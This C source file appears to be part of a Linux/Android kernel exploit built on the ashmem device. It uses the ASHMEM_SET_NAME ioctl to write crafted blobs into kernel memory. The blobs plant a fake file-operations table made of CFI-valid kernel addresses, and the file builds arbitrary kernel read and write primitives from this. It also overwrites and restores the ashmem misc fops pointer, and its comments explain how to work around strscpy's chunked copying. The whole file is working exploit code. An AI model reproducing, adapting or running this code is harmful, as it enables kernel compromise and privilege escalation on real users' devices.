#define _GNU_SOURCE
#include "ashmem_bridge.h"
#include "target.h"

#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <linux/ioctl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

#define ASHMEM_SET_NAME \
    _IOW(TAS305_ASHMEM_IOC_TYPE, 1, char[ASHMEM_NAME_LEN])

static void put64(unsigned char *bytes, size_t offset, uint64_t value) {
    memcpy(bytes + offset, &value, sizeof(value));
}

static void put32(unsigned char *bytes, size_t offset, uint32_t value) {
    memcpy(bytes + offset, &value, sizeof(value));
}

static int try_open_path(const char *path, char path_out[256]) {
    int fd = open(path, O_RDWR | O_CLOEXEC);
    if (fd >= 0 && path_out)
        (void)snprintf(path_out, 256, "%s", path);
    return fd;
}

int open_ashmem_device(char path_out[256]) {
    static const char *const fixed[] = {
        "/dev/ashmem", "/dev/ashmem0", "/dev/misc/ashmem"
    };
    if (path_out) path_out[0] = 0;
    for (size_t i = 0; i < sizeof(fixed) / sizeof(fixed[0]); i++) {
        int fd = try_open_path(fixed[i], path_out);
        if (fd >= 0) return fd;
    }
    for (unsigned i = 1; i <= 15; i++) {
        char path[64];
        if (snprintf(path, sizeof(path), "/dev/ashmem%u", i) >=
            (int)sizeof(path))
            continue;
        int fd = try_open_path(path, path_out);
        if (fd >= 0) return fd;
    }
    return -1;
}

static int value_has_zero_byte(uint64_t value) {
    for (unsigned i = 0; i < 8; i++)
        if (((value >> (i * 8U)) & 0xffU) == 0) return 1;
    return 0;
}

/* Exact strscpy writes eight-byte chunks.  Once a NUL occurs inside a
 * source chunk, the remainder of that chunk becomes zero. */
static int blob_encodable(const unsigned char *blob, size_t length) {
    if (!blob || !length || length >= ASHMEM_NAME_LEN) return 0;
    for (size_t start = 0; start < length; start += 8U) {
        int zero_seen = 0;
        size_t end = start + 8U;
        if (end > length) end = length;
        for (size_t i = start; i < end; i++) {
            if (!blob[i]) zero_seen = 1;
            else if (zero_seen) return 0;
        }
    }
    return 1;
}

static int set_blob_nonzero(int fd, const unsigned char *blob, size_t length) {
    if (fd < 0 || !blob || !length || length >= ASHMEM_NAME_LEN) return -1;
    char name[ASHMEM_NAME_LEN];
    memset(name, 1, sizeof(name));
    for (size_t i = 0; i < length; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[length] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_blob_zero_suffix(int fd, const unsigned char *blob,
                                size_t position) {
    if (fd < 0 || !blob || position >= ASHMEM_NAME_LEN) return -1;
    char name[ASHMEM_NAME_LEN];
    memset(name, 1, sizeof(name));
    for (size_t i = 0; i < position; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[position] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_name_blob(int fd, const unsigned char *blob, size_t length) {
    if (!blob_encodable(blob, length) ||
        set_blob_nonzero(fd, blob, length))
        return -1;
    size_t chunks = (length + 7U) / 8U;
    for (size_t chunk = chunks; chunk > 0; chunk--) {
        size_t start = (chunk - 1U) * 8U;
        size_t end = start + 8U;
        if (end > length) end = length;
        for (size_t i = start; i < end; i++) {
            if (!blob[i]) {
                if (set_blob_zero_suffix(fd, blob, i)) return -1;
                break;
            }
        }
    }
    return 0;
}

static int fake_callbacks(uint64_t values[9]) {
    const uint64_t callbacks[9] = {
        kaddr(OFF_ASHMEM_LLSEEK_CFI),
        kaddr(OFF_CONFIGFS_READ_FILE_CFI),
        kaddr(OFF_CONFIGFS_WRITE_BIN_CFI),
        kaddr(OFF_ASHMEM_READ_ITER_CFI),
        kaddr(OFF_ASHMEM_IOCTL_CFI),
        kaddr(OFF_COMPAT_ASHMEM_IOCTL_CFI),
        kaddr(OFF_ASHMEM_MMAP_CFI),
        kaddr(OFF_ASHMEM_OPEN_CFI),
        kaddr(OFF_ASHMEM_RELEASE_CFI)
    };
    for (size_t i = 0; i < 9; i++) {
        if (!tas305_kernel_ptr(callbacks[i]) ||
            value_has_zero_byte(callbacks[i]))
            return -1;
        values[i] = callbacks[i];
    }
    return 0;
}

int install_fake_fops_blob(int holder_fd, uint64_t fake_fops) {
    if (holder_fd < 0 || !tas305_kernel_ptr(fake_fops) ||
        (fake_fops & 7U) != 3U)
        return -1;
    uint64_t cb[9];
    if (fake_callbacks(cb)) return -1;

    enum { TABLE_BYTES = FOPS_SHOW_FDINFO_OFF + 8U };
    unsigned char blob[FAKE_FOPS_BLOB_OFF + TABLE_BYTES];
    memset(blob, 0, sizeof(blob));
    memset(blob, 1, FAKE_FOPS_BLOB_OFF);
    const size_t table = FAKE_FOPS_BLOB_OFF;
    put64(blob, table + FOPS_LLSEEK_OFF, cb[0]);
    put64(blob, table + FOPS_READ_OFF, cb[1]);
    put64(blob, table + FOPS_WRITE_OFF, cb[2]);
    put64(blob, table + FOPS_READ_ITER_OFF, cb[3]);
    put64(blob, table + FOPS_IOCTL_OFF, cb[4]);
    put64(blob, table + FOPS_COMPAT_IOCTL_OFF, cb[5]);
    put64(blob, table + FOPS_MMAP_OFF, cb[6]);
    put64(blob, table + FOPS_OPEN_OFF, cb[7]);
    put64(blob, table + FOPS_RELEASE_OFF, cb[8]);
    put64(blob, table + FOPS_SHOW_FDINFO_OFF,
          kaddr(OFF_ASHMEM_SHOW_FDINFO_CFI));
    /* owner, write_iter, flush and fasync remain NULL. */
    if (value_has_zero_byte(kaddr(OFF_ASHMEM_SHOW_FDINFO_CFI)) ||
        set_name_blob(holder_fd, blob, sizeof(blob)))
        return -1;
    printf("FAKE_FOPS table=0x%016llx bytes=%zu read=0x%016llx "
           "write=0x%016llx open=0x%016llx release=0x%016llx\n",
           (unsigned long long)fake_fops, sizeof(blob),
           (unsigned long long)cb[1], (unsigned long long)cb[2],
           (unsigned long long)cb[7], (unsigned long long)cb[8]);
    return 0;
}

int repair_fake_fops_header(int holder_fd) {
    uint64_t cb[9];
    if (holder_fd < 0 || fake_callbacks(cb)) return -1;
    unsigned char blob[FAKE_FOPS_BLOB_OFF + 16U];
    memset(blob, 0, sizeof(blob));
    memset(blob, 1, FAKE_FOPS_BLOB_OFF);
    put64(blob, FAKE_FOPS_BLOB_OFF + FOPS_LLSEEK_OFF, cb[0]);
    return set_name_blob(holder_fd, blob, sizeof(blob));
}

static int window_base(uint64_t address, size_t length, uint64_t *base,
                       off_t *position) {
    if (!length || length > 0x1000U || !base || !position ||
        !tas305_kernel_ptr(address) || address > UINT64_MAX - length)
        return -1;
    uint64_t aligned = address & ~0xffffffULL;
    uint64_t delta = address - aligned;
    if (!tas305_kernel_ptr(aligned) || delta > (uint64_t)INT_MAX - length ||
        (aligned & 0xffffffULL))
        return -1;
    for (unsigned i = 3; i < 8; i++)
        if (((aligned >> (i * 8U)) & 0xffU) == 0) return -1;
    *base = aligned;
    *position = (off_t)delta;
    return 0;
}

ssize_t kernel_read_data(int fd, uint64_t address, void *data, size_t length) {
    uint64_t base = 0;
    off_t position = 0;
    if (fd < 0 || !data || window_base(address, length, &base, &position)) {
        errno = EINVAL;
        return -1;
    }
    unsigned char blob[CFG_WRITE_IN_PROGRESS_OFF - ASHMEM_PREFIX_LEN + 1U];
    memset(blob, 1, sizeof(blob));
    put64(blob, CFG_PAGE_OFF - ASHMEM_PREFIX_LEN, base);
    memset(blob + CFG_MUTEX_OWNER_OFF - ASHMEM_PREFIX_LEN, 0,
           sizeof(blob) - (CFG_MUTEX_OWNER_OFF - ASHMEM_PREFIX_LEN));
    if (set_name_blob(fd, blob, sizeof(blob))) return -1;
    errno = 0;
    return pread(fd, data, length, position);
}

ssize_t kernel_write_data(int fd, uint64_t address, const void *data,
                          size_t length) {
    uint64_t base = 0;
    off_t position = 0;
    if (fd < 0 || !data || window_base(address, length, &base, &position)) {
        errno = EINVAL;
        return -1;
    }
    unsigned char blob[CFG_CB_MAX_SIZE_OFF - ASHMEM_PREFIX_LEN + 4U];
    memset(blob, 1, sizeof(blob));
    memset(blob + CFG_MUTEX_OWNER_OFF - ASHMEM_PREFIX_LEN, 0,
           CFG_BIN_BUFFER_OFF + 3U - CFG_MUTEX_OWNER_OFF);
    put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_PREFIX_LEN, base);
    put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_PREFIX_LEN, INT_MAX);
    put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_PREFIX_LEN, 0);
    if (set_name_blob(fd, blob, sizeof(blob))) return -1;
    errno = 0;
    return pwrite(fd, data, length, position);
}

int bridge_open_and_restore(const char *path, uint64_t fake_fops,
                            int *bridge_fd_out) {
    if (!path || !path[0] || !bridge_fd_out) return -1;
    *bridge_fd_out = -1;
    int fd = open(path, O_RDWR | O_CLOEXEC);
    if (fd < 0) return -1;
    const uint64_t slot = kaddr(OFF_ASHMEM_MISC_FOPS);
    const uint64_t original = kaddr(OFF_ASHMEM_FOPS);
    uint64_t after = 0;
    if (kernel_write_data(fd, slot, &original, sizeof(original)) !=
            (ssize_t)sizeof(original) ||
        kernel_read_data(fd, slot, &after, sizeof(after)) !=
            (ssize_t)sizeof(after) ||
        after != original) {
        close(fd);
        return -1;
    }
    printf("ASHMEM_GLOBAL_RESTORED slot=0x%016llx fake=0x%016llx "
           "original=0x%016llx\n", (unsigned long long)slot,
           (unsigned long long)fake_fops, (unsigned long long)after);
    *bridge_fd_out = fd;
    return 0;
}

int bridge_probe_data(int fd, uint64_t address, uint64_t *value) {
    if (!value) return -1;
    return kernel_read_data(fd, address, value, sizeof(*value)) ==
                   (ssize_t)sizeof(*value)
               ? 0
               : -1;
}
